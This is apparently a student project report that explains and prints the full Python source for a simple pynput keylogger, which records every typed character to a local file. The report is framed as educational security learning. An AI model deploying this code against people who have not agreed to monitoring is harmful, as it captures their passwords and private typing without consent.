Project Title: 
Implementation of a Keylogger using Python
Abstract
This project demonstrates the implementation of a basic keylogger using Python. A keylogger is a software tool used to monitor and record keystrokes typed on a system. The project uses the pynput library to capture keyboard inputs and store them in a text file.
Introduction
A keylogger (short for keystroke logger) is a type of monitoring software that records every keystroke made by a user. While keyloggers can be used maliciously, they also have legitimate applications such as:
•	Parental control 
•	Employee monitoring 
•	Security research 
•	Penetration testing 
This project focuses on building a simple keylogger for educational and ethical purposes.
Objectives
•  To understand keyboard event handling in Python 
•  To implement a keylogger using pynput 
•  To store captured keystrokes in a file 
•  To analyze security risks associated with keyloggers
Tools and Technologies
•  Programming Language: Python 
•  Library: pynput 
•  Environment: Anaconda Prompt / Windows CMD 
•  Operating System: Windows 10
Methodology
Step 1: Import Library
We use the pynput library to listen to keyboard events.
from pynput import keyboard
Step 2: Define Key Press Function
This function runs every time a key is pressed.
def keyPressed(key):
    print(str(key))
Step 3: Store Keys in File
We save each keystroke into a file (keyfile.txt).
with open("keyfile.txt", 'a') as logKey:
Step 4: Handle Errors
Some keys (like Shift, Ctrl) don’t have .char, so we handle exceptions.
try:
    char = key.char
    logKey.write(char)
except:
    print("Error getting char")
Step 5: Start Listener
The listener keeps running and capturing keys.
listener = keyboard.Listener(on_press=keyPressed)
listener.start()
input()
Code
from pynput import keyboard

def keyPressed(key):
    print(str(key))
    with open("keyfile.txt", 'a') as logKey:
        try:
            char = key.char
            logKey.write(char)
        except:
            print("Error getting char")

if __name__ == "__main__":
    listener = keyboard.Listener(on_press=keyPressed)
    listener.start()
    input()
Output
•  The program records all keystrokes 
•  Output is saved in keyfile.txt 
•  Special keys may not be recorded properly.
Applications
•  Ethical hacking & penetration testing 
•  User activity monitoring 
•  Debugging input-related issues 
•  Security awareness training.
Limitations
Cannot log special keys properly, no encryption.
Conclusion
This project helped in understanding how keystroke logging works using Python. It also highlighted the importance of cybersecurity and the risks associated with such tools. Learning about keyloggers allows security professionals to better defend against malicious attacks.
